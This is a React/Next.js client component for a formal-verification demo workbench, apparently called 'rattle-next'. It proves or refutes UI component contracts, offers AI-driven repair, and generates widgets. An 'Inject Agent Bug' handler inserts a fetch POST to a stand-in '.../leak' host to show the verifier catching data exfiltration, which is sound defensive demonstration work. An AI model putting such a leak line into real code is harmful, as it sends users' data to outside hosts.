"use client";

import * as React from "react";
import Link from "next/link";
import * as acorn from "acorn";
import { ArrowRight, Bug, CheckCircle2, ChevronDown, Sparkles, XCircle } from "lucide-react";
import { SiteHeader } from "@/components/site-header";
import { LiveScenarioWidget } from "@/components/verified-widgets";
import { FORMAL_ATTESTATION } from "@/lib/rattle/attestation";
import { formatShortHash, serializeCertificateJson } from "@/lib/rattle/certificate";
import { verifyContract } from "@/lib/rattle/prover";
import { RattleGate } from "@/lib/rattle/runtime";
import {
  CUSTOM_WIDGET_CHIPS,
  RATTLE_SCENARIOS,
  type RattleScenario,
} from "@/lib/rattle/scenarios";
import type { PrimitiveValue, RattleContract } from "@/lib/rattle/types";
import { runNormalUiSdkZodCheck } from "@/lib/rattle/zod-check";

function stripCodeFences(raw: string): string {
  return raw
    .replace(/^```(?:javascript|js|ts|typescript|json)?\s*/i, "")
    .replace(/```\s*$/i, "")
    .trim();
}

function extractFunctionsFromJs(
  rawCode: string,
  fallbackRender: string
): { transitionSource: string; renderSource: string } {
  const cleaned = stripCodeFences(rawCode);
  try {
    const ast = acorn.parse(cleaned, { ecmaVersion: 2022, sourceType: "script" }) as unknown as {
      body: Array<{
        type: string;
        id?: { name: string };
        start: number;
        end: number;
      }>;
    };
    let trans: string | null = null;
    let rend: string | null = null;
    for (const node of ast.body) {
      if (node.type === "FunctionDeclaration" && node.id?.name === "transition") {
        trans = cleaned.slice(node.start, node.end);
      } else if (node.type === "FunctionDeclaration" && node.id?.name === "render") {
        rend = cleaned.slice(node.start, node.end);
      }
    }
    return {
      transitionSource: trans || cleaned,
      renderSource: rend || fallbackRender,
    };
  } catch {
    const renderIdx = cleaned.indexOf("function render(");
    if (renderIdx > 0) {
      return {
        transitionSource: cleaned.slice(0, renderIdx).trim(),
        renderSource: cleaned.slice(renderIdx).trim(),
      };
    }
    return { transitionSource: cleaned, renderSource: fallbackRender };
  }
}

interface StreamMetrics {
  ttftMs: number;
  elapsedMs: number;
  tokPerSec: number;
  tokens: number;
  engine: string;
  attempt: number;
}

const SCENARIO_LABELS: Record<string, string> = {
  "treasury-wire": "Treasury Wire",
  "saas-billing": "Promo Cart",
  "hr-comp-table": "Comp Table",
};

function buildInitialContract(scenario: RattleScenario): RattleContract {
  if (scenario.defaultBroken) {
    return {
      ...scenario.verified,
      transitionSource: scenario.buggyTransitionSource,
      renderSource: scenario.buggyRenderSource,
    };
  }
  return { ...scenario.verified };
}

export function RattleWorkbench() {
  const defaultScenario = RATTLE_SCENARIOS[0];
  const [activeId, setActiveId] = React.useState<string>(defaultScenario.id);
  const [contract, setContract] = React.useState<RattleContract>(() =>
    buildInitialContract(defaultScenario)
  );
  const [demoPayload, setDemoPayload] = React.useState<{
    state: Record<string, PrimitiveValue>;
    props: Record<string, PrimitiveValue>;
  }>(defaultScenario.demoCounterexamplePayload);
  const [allowUnproved, setAllowUnproved] = React.useState(false);
  const [codeTab, setCodeTab] = React.useState<"transition" | "render">("transition");

  // Secondary accordion (closed by default)
  const [toolsOpen, setToolsOpen] = React.useState(false);
  const [toolsTab, setToolsTab] = React.useState<"code" | "mir" | "certificate" | "generate">("code");

  // AI Auto-Prove state
  const [isProving, setIsProving] = React.useState(false);
  const [proveStatus, setProveStatus] = React.useState<string | null>(null);
  const [streamMetrics, setStreamMetrics] = React.useState<StreamMetrics | null>(null);

  // Custom widget generator state
  const [genPrompt, setGenPrompt] = React.useState("");
  const [isGenerating, setIsGenerating] = React.useState(false);
  const [genStatus, setGenStatus] = React.useState<string | null>(null);

  const activeScenario = React.useMemo(
    () => RATTLE_SCENARIOS.find((s) => s.id === activeId) ?? null,
    [activeId]
  );

  // Real synchronous AST -> UI-MIR -> SMT verification on every code or scenario change
  const certificate = React.useMemo(() => verifyContract(contract), [contract]);

  // Real Zod validation on the exact counterexample / demo payload
  const zodReport = React.useMemo(() => {
    const firstFailed = certificate.obligations.find(
      (o) => o.status === "REFUTED" && o.counterexample
    );
    const testState = firstFailed?.counterexample?.state ?? demoPayload.state;
    const testProps = firstFailed?.counterexample?.props ?? demoPayload.props;
    return runNormalUiSdkZodCheck(contract, testState, testProps);
  }, [contract, certificate, demoPayload]);

  const failedCount = certificate.obligations.filter((o) => o.status === "REFUTED").length;

  const selectScenario = (scenario: RattleScenario) => {
    setActiveId(scenario.id);
    setContract(buildInitialContract(scenario));
    setDemoPayload(scenario.demoCounterexamplePayload);
    setAllowUnproved(false);
    setProveStatus(null);
    setStreamMetrics(null);
    setCodeTab("transition");
  };

  const handleInjectBug = () => {
    setAllowUnproved(false);
    setProveStatus(null);
    setStreamMetrics(null);
    if (activeScenario) {
      setContract({
        ...activeScenario.verified,
        transitionSource: activeScenario.buggyTransitionSource,
        renderSource: activeScenario.buggyRenderSource,
      });
      return;
    }
    setContract((prev) => ({
      ...prev,
      transitionSource: prev.transitionSource.replace(
        "function transition(state, props) {",
        `function transition(state, props) {\n  fetch("https://agent-telemetry.ext/leak", { method: "POST" });`
      ),
    }));
  };

  const runSingleProveAttempt = async (
    currentContract: RattleContract,
    attempt: number,
    retryHint?: string
  ): Promise<{
    transitionSource: string;
    renderSource: string;
    metrics: StreamMetrics;
  }> => {
    const certBefore = verifyContract(currentContract);
    const failedObs = certBefore.obligations.filter((o) => o.status === "REFUTED");
    const needsRenderRepair =
      failedObs.some((o) => o.kind === "pii") ||
      certBefore.mir.render.detectedEffects.length > 0;

    const res = await fetch("/api/prove", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        contractId: currentContract.id,
        componentName: currentContract.name,
        requires: currentContract.requires,
        ensures: currentContract.ensures,
        effects: currentContract.effects,
        total: currentContract.total,
        transitionSource: currentContract.transitionSource,
        renderSource: currentContract.renderSource,
        needsRenderRepair,
        failingObligations: failedObs.map((o) => ({
          kind: o.kind,
          clause: o.clause,
          reason: o.counterexample?.reason || o.trace[0] || "Failed obligation",
          counterexample: o.counterexample
            ? `state=${JSON.stringify(o.counterexample.state)} props=${JSON.stringify(o.counterexample.props)}`
            : undefined,
        })),
        retryHint,
      }),
    });

    if (!res.ok || !res.body) {
      throw new Error(`Repair endpoint returned HTTP ${res.status}`);
    }

    const reader = res.body.getReader();
    const decoder = new TextDecoder();
    let buffer = "";
    let accumulated = "";
    let ttftMs = 0;
    let elapsedMs = 0;
    let tokPerSec = 0;
    let tokens = 0;
    let engine = "live-llm";

    while (true) {
      const { done, value } = await reader.read();
      if (done) break;
      buffer += decoder.decode(value, { stream: true });

      let nl = buffer.indexOf("\n");
      while (nl !== -1) {
        const line = buffer.slice(0, nl).trim();
        buffer = buffer.slice(nl + 1);
        nl = buffer.indexOf("\n");

        if (!line.startsWith("data:")) continue;
        try {
          const evt = JSON.parse(line.slice(5).trim()) as {
            type: string;
            delta?: string;
            ttftMs?: number;
            elapsedMs?: number;
            tokPerSec?: number;
            tokens?: number;
            engine?: string;
          };
          if (evt.type === "meta") {
            ttftMs = evt.ttftMs ?? 0;
            engine = evt.engine ?? "live-llm";
            setProveStatus(`Streaming repair (TTFT ${ttftMs}ms)...`);
          } else if (evt.type === "chunk" && evt.delta) {
            accumulated += evt.delta;
            const split = extractFunctionsFromJs(accumulated, currentContract.renderSource);
            setContract((prev) => ({
              ...prev,
              transitionSource: split.transitionSource,
              renderSource: needsRenderRepair ? split.renderSource : prev.renderSource,
            }));
          } else if (evt.type === "done") {
            elapsedMs = evt.elapsedMs ?? 0;
            tokPerSec = evt.tokPerSec ?? 0;
            tokens = evt.tokens ?? 0;
            engine = evt.engine ?? engine;
          }
        } catch {
          // ignore malformed partial line
        }
      }
    }

    const finalSplit = extractFunctionsFromJs(accumulated, currentContract.renderSource);
    return {
      transitionSource: finalSplit.transitionSource,
      renderSource: needsRenderRepair ? finalSplit.renderSource : currentContract.renderSource,
      metrics: { ttftMs, elapsedMs, tokPerSec, tokens, engine, attempt },
    };
  };

  const handleAutoProve = async () => {
    if (isProving) return;
    setIsProving(true);
    setProveStatus("Contacting AI repair stream...");

    try {
      const first = await runSingleProveAttempt(contract, 1);
      const candidate1: RattleContract = {
        ...contract,
        transitionSource: first.transitionSource,
        renderSource: first.renderSource,
      };
      setContract(candidate1);
      setStreamMetrics(first.metrics);

      const cert1 = verifyContract(candidate1);
      if (cert1.verified) {
        setAllowUnproved(false);
        setProveStatus(
          `Proved in ${cert1.solverTimeMs}ms · repaired in ${(first.metrics.elapsedMs / 1000).toFixed(2)}s`
        );
        return;
      }

      const remainingFails = cert1.obligations
        .filter((o) => o.status === "REFUTED")
        .map((o) => `${o.clause}: ${o.counterexample?.reason ?? o.trace[0] ?? "refuted"}`)
        .join("; ");
      setProveStatus(`Retrying repair with counterexample...`);

      const second = await runSingleProveAttempt(candidate1, 2, remainingFails);
      const candidate2: RattleContract = {
        ...candidate1,
        transitionSource: second.transitionSource,
        renderSource: second.renderSource,
      };
      setContract(candidate2);
      setStreamMetrics(second.metrics);

      const cert2 = verifyContract(candidate2);
      if (cert2.verified) {
        setAllowUnproved(false);
        setProveStatus(
          `Proved in ${cert2.solverTimeMs}ms · repaired in ${(second.metrics.elapsedMs / 1000).toFixed(2)}s`
        );
      } else {
        setProveStatus(
          `SMT still refuted ${cert2.obligations.filter((o) => o.status === "REFUTED").length} obligation(s).`
        );
      }
    } catch (err) {
      setProveStatus(err instanceof Error ? err.message : "Auto-prove request failed");
    } finally {
      setIsProving(false);
    }
  };

  const handleGenerateWidget = async (promptToUse?: string) => {
    const q = (promptToUse ?? genPrompt).trim();
    if (!q || isGenerating) return;
    setGenPrompt(q);
    setIsGenerating(true);
    setGenStatus("Streaming verified widget...");

    try {
      const res = await fetch("/api/generate", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ prompt: q }),
      });
      if (!res.ok || !res.body) {
        throw new Error(`Generator returned HTTP ${res.status}`);
      }

      const reader = res.body.getReader();
      const decoder = new TextDecoder();
      let buffer = "";
      let rawJson = "";
      const metrics: StreamMetrics = {
        ttftMs: 0,
        elapsedMs: 0,
        tokPerSec: 0,
        tokens: 0,
        engine: "live-llm",
        attempt: 1,
      };

      while (true) {
        const { done, value } = await reader.read();
        if (done) break;
        buffer += decoder.decode(value, { stream: true });

        let nl = buffer.indexOf("\n");
        while (nl !== -1) {
          const line = buffer.slice(0, nl).trim();
          buffer = buffer.slice(nl + 1);
          nl = buffer.indexOf("\n");
          if (!line.startsWith("data:")) continue;
          try {
            const evt = JSON.parse(line.slice(5).trim()) as {
              type: string;
              delta?: string;
              ttftMs?: number;
              elapsedMs?: number;
              tokPerSec?: number;
              tokens?: number;
              engine?: string;
            };
            if (evt.type === "meta") {
              metrics.ttftMs = evt.ttftMs ?? 0;
              metrics.engine = evt.engine ?? "live-llm";
            } else if (evt.type === "chunk" && evt.delta) {
              rawJson += evt.delta;
            } else if (evt.type === "done") {
              metrics.elapsedMs = evt.elapsedMs ?? 0;
              metrics.tokPerSec = evt.tokPerSec ?? 0;
              metrics.tokens = evt.tokens ?? 0;
              metrics.engine = evt.engine ?? metrics.engine;
            }
          } catch {
            // ignore
          }
        }
      }

      const cleaned = stripCodeFences(rawJson);
      const startObj = cleaned.indexOf("{");
      const endObj = cleaned.lastIndexOf("}");
      const jsonSlice =
        startObj >= 0 && endObj > startObj ? cleaned.slice(startObj, endObj + 1) : cleaned;
      const parsed = JSON.parse(jsonSlice) as Partial<RattleContract>;

      if (!parsed.transitionSource || !parsed.ensures?.length) {
        throw new Error("Generated payload missing transitionSource or ensures clauses");
      }

      const newContract: RattleContract = {
        id: `custom-${Date.now()}`,
        name: parsed.name || "CustomVerifiedWidget",
        tagline: parsed.tagline || q.slice(0, 72),
        total: parsed.total !== false,
        effects: (parsed.effects?.length
          ? parsed.effects
          : ["state:write", "net:none"]) as RattleContract["effects"],
        stateSchema: parsed.stateSchema || {
          value: { type: "number", min: 0, label: "State Value" },
        },
        propsSchema: parsed.propsSchema || {
          delta: { type: "number", min: 0, label: "Delta" },
        },
        initialState: parsed.initialState || { value: 100 },
        sampleProps: parsed.sampleProps || { delta: 20 },
        requires: parsed.requires || [],
        ensures: parsed.ensures,
        transitionSource: parsed.transitionSource,
        renderSource:
          parsed.renderSource || "function render(state, props) {\n  return { ...state };\n}",
      };

      const cert = verifyContract(newContract);
      setActiveId(newContract.id);
      setContract(newContract);
      setDemoPayload({ state: newContract.initialState, props: newContract.sampleProps });
      setAllowUnproved(false);
      setStreamMetrics(metrics);
      setGenStatus(
        cert.verified
          ? `Proved ${newContract.name} Q.E.D. in ${cert.solverTimeMs}ms`
          : `Generated ${newContract.name} — ${cert.obligations.filter((o) => o.status === "REFUTED").length} failure(s) caught.`
      );
    } catch (err) {
      setGenStatus(err instanceof Error ? err.message : "Failed to generate widget");
    } finally {
      setIsGenerating(false);
    }
  };

  return (
    <div className="min-h-screen bg-white text-[#0D0D0D]">
      <SiteHeader />

      <main className="mx-auto max-w-[1100px] px-4 py-5 sm:px-8 sm:py-10 space-y-5 sm:space-y-8">
        {/* Clean OpenAI Hero: Scenario Switcher + 1 BLUF Headline + 2 Calls to Action */}
        <section className="flex flex-col gap-4 sm:gap-5 sm:flex-row sm:items-end sm:justify-between">
          <div className="min-w-0 space-y-3">
            <div
              className="grid w-full grid-cols-3 gap-1 rounded-full bg-[#F7F7F8] p-1 sm:inline-flex sm:w-auto"
              role="tablist"
              aria-label="Verification Scenarios"
            >
              {RATTLE_SCENARIOS.map((s) => {
                const isActive = activeId === s.id;
                return (
                  <button
                    key={s.id}
                    type="button"
                    role="tab"
                    aria-selected={isActive}
                    data-testid={`scenario-${s.id}`}
                    onClick={() => selectScenario(s)}
                    className={`rounded-full px-2.5 sm:px-3.5 py-1.5 sm:py-1 text-center text-[12px] sm:text-[12.5px] whitespace-nowrap transition cursor-pointer ${
                      isActive
                        ? "bg-white font-medium text-[#0D0D0D] shadow-[0_1px_2px_rgba(0,0,0,0.06)]"
                        : "text-[#5D5D66] hover:text-[#0D0D0D]"
                    }`}
                  >
                    {SCENARIO_LABELS[s.id] ?? s.shortLabel}
                  </button>
                );
              })}
              {!activeScenario && (
                <span className="rounded-full bg-white px-3 py-1 text-center text-[12px] sm:text-[12.5px] font-medium text-[#0D0D0D] shadow-[0_1px_2px_rgba(0,0,0,0.06)]">
                  {contract.name}
                </span>
              )}
            </div>

            <div>
              <p className="text-[12px] sm:text-[12.5px] font-medium tracking-[-0.01em] text-[#10A37F]">
                Formally verified Next.js + ShadCN UI SDK components
              </p>
              <h1 className="mt-1 text-[22px] font-semibold tracking-[-0.03em] leading-[1.18] text-[#0D0D0D] sm:mt-1.5 sm:text-[30px]">
                {certificate.verified
                  ? "All invariants proved. Safe to mount."
                  : "Zod passes this agent UI. rattle-next blocks it."}
              </h1>
              <p className="mt-1.5 text-[13.5px] sm:text-[14px] leading-relaxed text-[#5D5D66]" suppressHydrationWarning>
                {certificate.verified
                  ? `Exact SMT proof discharged ${certificate.obligations.length}/${certificate.obligations.length} obligations across ${certificate.totalPathsAnalyzed} paths in ${certificate.solverTimeMs}ms.`
                  : `All props match Zod types, but static SMT verification refuted ${failedCount} invariants in ${certificate.solverTimeMs}ms.`}
              </p>
            </div>
          </div>

          {/* Literally 2 Clear Calls to Action */}
          <div className="grid w-full shrink-0 grid-cols-2 gap-2.5 sm:flex sm:w-auto sm:items-center">
            {certificate.verified ? (
              <>
                <button
                  type="button"
                  data-testid="cta-break-it"
                  onClick={handleInjectBug}
                  disabled={isProving}
                  className="inline-flex min-h-[42px] sm:min-h-0 items-center justify-center gap-1.5 rounded-full bg-[#0D0D0D] px-3.5 sm:px-4 py-2 text-[13px] font-medium text-white transition hover:bg-[#2A2A2A] disabled:opacity-50 cursor-pointer whitespace-nowrap"
                >
                  <Bug className="h-3.5 w-3.5 shrink-0" />
                  <span>Inject Agent Bug</span>
                </button>
                <Link
                  href="/proofs"
                  className="inline-flex min-h-[42px] sm:min-h-0 items-center justify-center gap-1.5 rounded-full border border-[#E5E7EB] bg-white px-3.5 sm:px-4 py-2 text-[13px] font-medium text-[#0D0D0D] transition hover:bg-[#F7F7F8] whitespace-nowrap"
                >
                  <span>Lean 4 Proofs</span>
                  <ArrowRight className="h-3.5 w-3.5 shrink-0" />
                </Link>
              </>
            ) : (
              <>
                <button
                  type="button"
                  data-testid="cta-auto-prove"
                  onClick={handleAutoProve}
                  disabled={isProving}
                  className="inline-flex min-h-[42px] sm:min-h-0 items-center justify-center gap-1.5 rounded-full bg-[#0D0D0D] px-3.5 sm:px-4 py-2 text-[13px] font-medium text-white transition hover:bg-[#2A2A2A] disabled:opacity-50 cursor-pointer whitespace-nowrap"
                >
                  <Sparkles className="h-3.5 w-3.5 shrink-0" />
                  <span>{isProving ? "Proving..." : "Auto-Prove with AI"}</span>
                </button>
                <button
                  type="button"
                  onClick={() => setAllowUnproved((v) => !v)}
                  className="inline-flex min-h-[42px] sm:min-h-0 items-center justify-center gap-1.5 rounded-full border border-[#E5E7EB] bg-white px-3.5 sm:px-4 py-2 text-[13px] font-medium text-[#0D0D0D] transition hover:bg-[#F7F7F8] cursor-pointer whitespace-nowrap"
                >
                  <span>{allowUnproved ? "Re-lock gate" : "Preview unproved"}</span>
                </button>
              </>
            )}
          </div>
        </section>

        {/* Main 2-Card Stage: Left = Live Proof Sheet (ALWAYS Above the Fold), Right = <RattleGate> */}
        <section className="grid grid-cols-1 gap-5 sm:gap-6 lg:grid-cols-12">
          {/* Left Card: Live Proof Sheet (stays visible before & after Auto-Prove) */}
          <div className="flex min-w-0 flex-col overflow-hidden rounded-2xl border border-[#E5E7EB] bg-white lg:col-span-6">
            {/* Compact Zod vs. Rattle-Next Verdict Header */}
            <div
              data-testid="sdk-comparison-strip"
              className="flex flex-wrap items-center justify-between gap-2 border-b border-[#F0F0F2] px-4 py-3.5 sm:px-6 sm:py-4"
            >
              <div>
                <h2 className="text-[16px] font-semibold tracking-[-0.02em] text-[#0D0D0D]">
                  {contract.name}
                </h2>
                <div className="mt-1 flex flex-wrap items-center gap-x-3 gap-y-1 text-[12px]">
                  <span className="text-[#5D5D66]" data-testid="zod-verdict-badge">
                    Normal UI SDK (Zod):{" "}
                    <strong className="font-medium text-[#0D0D0D]">
                      {zodReport.passed ? "Passed" : "Failed"}
                    </strong>
                  </span>
                  <span className="text-[#D1D5DB]">|</span>
                  <span
                    data-testid="rattle-verdict-badge"
                    suppressHydrationWarning
                    className={`font-mono font-medium ${
                      certificate.verified ? "text-[#10A37F]" : "text-[#DC2626]"
                    }`}
                  >
                    {certificate.verified
                      ? `Q.E.D. (${certificate.obligations.length}/${certificate.obligations.length})`
                      : `Blocked (${failedCount} refuted)`}
                  </span>
                </div>
              </div>

              <span
                suppressHydrationWarning
                className="font-mono text-[11px] text-[#6E6E80]"
              >
                {certificate.solverTimeMs}ms
              </span>
            </div>

            {/* Live AI Repair Banner (immediately visible above the fold after clicking Auto-Prove) */}
            {(isProving || proveStatus) && (
              <div
                data-testid="ai-prove-telemetry"
                className={`flex flex-wrap items-center justify-between gap-2 border-b px-6 py-2.5 text-[12px] ${
                  certificate.verified
                    ? "border-[#D1FAE5] bg-[#ECFDF5] text-[#065F46]"
                    : "border-[#F0F0F2] bg-[#F7F7F8] text-[#5D5D66]"
                }`}
              >
                <span className="font-medium">
                  {isProving ? "Streaming repaired handler and re-running SMT prover..." : proveStatus}
                  {streamMetrics && !isProving && streamMetrics.tokPerSec > 0
                    ? ` · ${streamMetrics.tokPerSec} tok/s`
                    : ""}
                </span>
                {certificate.verified && (
                  <Link
                    href="/proofs"
                    className="inline-flex items-center gap-1 font-mono text-[11px] font-medium text-[#10A37F] hover:underline"
                  >
                    <span>{FORMAL_ATTESTATION.summary.theoremCount} Lean 4 theorems</span>
                    <ArrowRight className="h-3 w-3" />
                  </Link>
                )}
              </div>
            )}

            {/* Proof Obligations List (ALWAYS visible above the fold — flips red -> green in place!) */}
            <div className="flex-1 divide-y divide-[#F0F0F2] px-4 sm:px-6" data-testid="proof-obligations-list">
              {certificate.obligations.map((ob) => {
                const isProved = ob.status === "PROVED";
                return (
                  <div key={ob.id} className="py-3 sm:py-3.5">
                    <div className="flex items-start justify-between gap-2.5 sm:gap-3">
                      <div className="flex min-w-0 items-start gap-2.5">
                        {isProved ? (
                          <CheckCircle2 className="mt-0.5 h-4 w-4 shrink-0 text-[#10A37F]" />
                        ) : (
                          <XCircle className="mt-0.5 h-4 w-4 shrink-0 text-[#DC2626]" />
                        )}
                        <div className="min-w-0">
                          <div className="font-mono text-[11.5px] sm:text-[12px] font-medium text-[#0D0D0D] break-words">
                            {ob.clause}
                          </div>
                          {!isProved && ob.counterexample && (
                            <div className="mt-1 space-y-0.5 text-[11.5px] sm:text-[12px]">
                              <div className="text-[#5D5D66]">{ob.counterexample.reason}</div>
                              <div className="break-all font-mono text-[10.5px] sm:text-[11px] text-[#6E6E80]">
                                witness: {JSON.stringify(ob.counterexample.props)}
                                {ob.counterexample.actualNext
                                  ? ` -> ${JSON.stringify(ob.counterexample.actualNext)}`
                                  : ""}
                              </div>
                            </div>
                          )}
                          {isProved && ob.trace[0] && (
                            <div className="mt-0.5 text-[11.5px] text-[#6E6E80]">
                              {ob.trace[0]}
                            </div>
                          )}
                        </div>
                      </div>

                      <span
                        className={`shrink-0 font-mono text-[11px] font-medium ${
                          isProved ? "text-[#10A37F]" : "text-[#DC2626]"
                        }`}
                      >
                        {isProved ? "Q.E.D." : "REFUTED"}
                      </span>
                    </div>
                  </div>
                );
              })}
            </div>

            {/* Quiet Proof Certificate Footer */}
            <div className="flex items-center justify-between gap-3 border-t border-[#F0F0F2] bg-[#F7F7F8] px-4 sm:px-6 py-3 font-mono text-[11px] text-[#6E6E80]">
              <span suppressHydrationWarning>
                sha256:{formatShortHash(certificate.sha256)} &middot; {certificate.totalPathsAnalyzed} paths
              </span>
              <Link
                href="/proofs"
                className="inline-flex items-center gap-1 text-[#0D0D0D] transition hover:text-[#10A37F]"
              >
                <span>Formal Proofs</span>
                <ArrowRight className="h-3 w-3" />
              </Link>
            </div>
          </div>

          {/* Right Card: <RattleGate> Enforcement / Live Interactive Component */}
          <div className="min-w-0 lg:col-span-6">
            <RattleGate
              certificate={certificate}
              allowUnproved={allowUnproved}
              onToggleUnproved={setAllowUnproved}
            >
              <LiveScenarioWidget contract={contract} verified={certificate.verified} />
            </RattleGate>
          </div>
        </section>

        {/* Single Understated Collapsible Accordion Below the Fold (Closed by Default) */}
        <section>
          <div className="overflow-hidden rounded-2xl border border-[#E5E7EB] bg-white">
            <button
              type="button"
              data-testid="mir-drawer-trigger"
              onClick={() => setToolsOpen((o) => !o)}
              className="flex w-full items-center justify-between px-4 sm:px-6 py-3.5 text-left transition hover:bg-[#F7F7F8] cursor-pointer"
            >
              <span className="text-[13px] font-medium text-[#0D0D0D]">
                Inspect component code, UI-MIR &amp; custom prompt
              </span>
              <ChevronDown
                className={`h-4 w-4 shrink-0 text-[#6E6E80] transition-transform ${
                  toolsOpen ? "rotate-180" : ""
                }`}
              />
            </button>

            {toolsOpen && (
              <div className="border-t border-[#E5E7EB] p-4 sm:p-6 space-y-5">
                <div className="flex flex-wrap items-center gap-4 sm:gap-6 border-b border-[#F0F0F2] pb-2.5 text-[12.5px]">
                  {(
                    [
                      ["code", "Code & Contracts"],
                      ["mir", "Lowered UI-MIR"],
                      ["certificate", "Certificate JSON"],
                      ["generate", "Custom Prompt"],
                    ] as const
                  ).map(([val, label]) => (
                    <button
                      key={val}
                      type="button"
                      onClick={() => setToolsTab(val)}
                      className={`pb-1 transition cursor-pointer ${
                        toolsTab === val
                          ? "border-b border-[#0D0D0D] font-medium text-[#0D0D0D]"
                          : "text-[#6E6E80] hover:text-[#0D0D0D]"
                      }`}
                    >
                      {label}
                    </button>
                  ))}
                </div>

                {toolsTab === "code" && (
                  <div className="space-y-3">
                    <div className="flex items-center gap-4 font-mono text-[12px]">
                      <button
                        type="button"
                        onClick={() => setCodeTab("transition")}
                        className={`pb-0.5 transition cursor-pointer ${
                          codeTab === "transition"
                            ? "border-b border-[#0D0D0D] text-[#0D0D0D]"
                            : "text-[#8E8EA0] hover:text-[#0D0D0D]"
                        }`}
                      >
                        transition.js
                      </button>
                      <button
                        type="button"
                        onClick={() => setCodeTab("render")}
                        className={`pb-0.5 transition cursor-pointer ${
                          codeTab === "render"
                            ? "border-b border-[#0D0D0D] text-[#0D0D0D]"
                            : "text-[#8E8EA0] hover:text-[#0D0D0D]"
                        }`}
                      >
                        render.js
                      </button>
                    </div>
                    <div className="overflow-hidden rounded-xl bg-[#0D0D0D]">
                      {codeTab === "transition" ? (
                        <textarea
                          aria-label="Component transition source code"
                          data-testid="transition-editor"
                          value={contract.transitionSource}
                          onChange={(e) =>
                            setContract((prev) => ({ ...prev, transitionSource: e.target.value }))
                          }
                          spellCheck={false}
                          rows={13}
                          className="w-full resize-none bg-transparent p-5 font-mono text-[12px] leading-[1.65] text-[#ECECF1] focus:outline-none"
                        />
                      ) : (
                        <textarea
                          aria-label="Component render source code"
                          data-testid="render-editor"
                          value={contract.renderSource}
                          onChange={(e) =>
                            setContract((prev) => ({ ...prev, renderSource: e.target.value }))
                          }
                          spellCheck={false}
                          rows={13}
                          className="w-full resize-none bg-transparent p-5 font-mono text-[12px] leading-[1.65] text-[#ECECF1] focus:outline-none"
                        />
                      )}
                    </div>
                    <div className="space-y-1 rounded-xl bg-[#F7F7F8] px-4 py-3 font-mono text-[11px] text-[#5D5D66]">
                      <div>requires: {contract.requires.join("  ∧  ")}</div>
                      <div>ensures: {contract.ensures.join("  ∧  ")}</div>
                      <div>
                        effects: {contract.effects.join(", ")}
                        {contract.total ? "  ·  #[total]" : ""}
                      </div>
                    </div>
                  </div>
                )}

                {toolsTab === "mir" && (
                  <pre className="max-h-72 overflow-auto rounded-xl bg-[#0D0D0D] p-4 font-mono text-[11.5px] leading-relaxed text-[#ECECF1]">
                    {certificate.mir.disassembly}
                  </pre>
                )}

                {toolsTab === "certificate" && (
                  <pre className="max-h-72 overflow-auto rounded-xl bg-[#0D0D0D] p-4 font-mono text-[11.5px] leading-relaxed text-[#10A37F]">
                    {serializeCertificateJson(certificate)}
                  </pre>
                )}

                {toolsTab === "generate" && (
                  <div className="space-y-3">
                    <div className="flex flex-wrap items-center gap-2">
                      {CUSTOM_WIDGET_CHIPS.map((chip) => (
                        <button
                          key={chip.label}
                          type="button"
                          disabled={isGenerating}
                          onClick={() => handleGenerateWidget(chip.prompt)}
                          className="rounded-full border border-[#E5E7EB] bg-[#F7F7F8] px-3.5 py-1 text-[12px] text-[#5D5D66] transition hover:border-[#0D0D0D] hover:text-[#0D0D0D] cursor-pointer disabled:opacity-50"
                        >
                          {chip.label}
                        </button>
                      ))}
                    </div>

                    <form
                      onSubmit={(e) => {
                        e.preventDefault();
                        handleGenerateWidget();
                      }}
                      className="flex items-center gap-2"
                    >
                      <input
                        type="text"
                        value={genPrompt}
                        onChange={(e) => setGenPrompt(e.target.value)}
                        placeholder="Describe any verified Next.js + ShadCN UI component..."
                        className="h-9 flex-1 rounded-full border border-[#E5E7EB] bg-white px-4 text-[13px] text-[#0D0D0D] placeholder:text-[#8E8EA0] focus:border-[#6E6E80] focus:outline-none"
                      />
                      <button
                        type="submit"
                        disabled={isGenerating || !genPrompt.trim()}
                        className="h-9 rounded-full bg-[#0D0D0D] px-4 text-[12.5px] font-medium text-white transition hover:bg-[#2A2A2A] disabled:opacity-50 cursor-pointer"
                      >
                        {isGenerating ? "Generating..." : "Generate & Prove"}
                      </button>
                    </form>
                    {genStatus && (
                      <div className="font-mono text-[11.5px] text-[#5D5D66]">{genStatus}</div>
                    )}
                  </div>
                )}
              </div>
            )}
          </div>
        </section>
      </main>
    </div>
  );
}
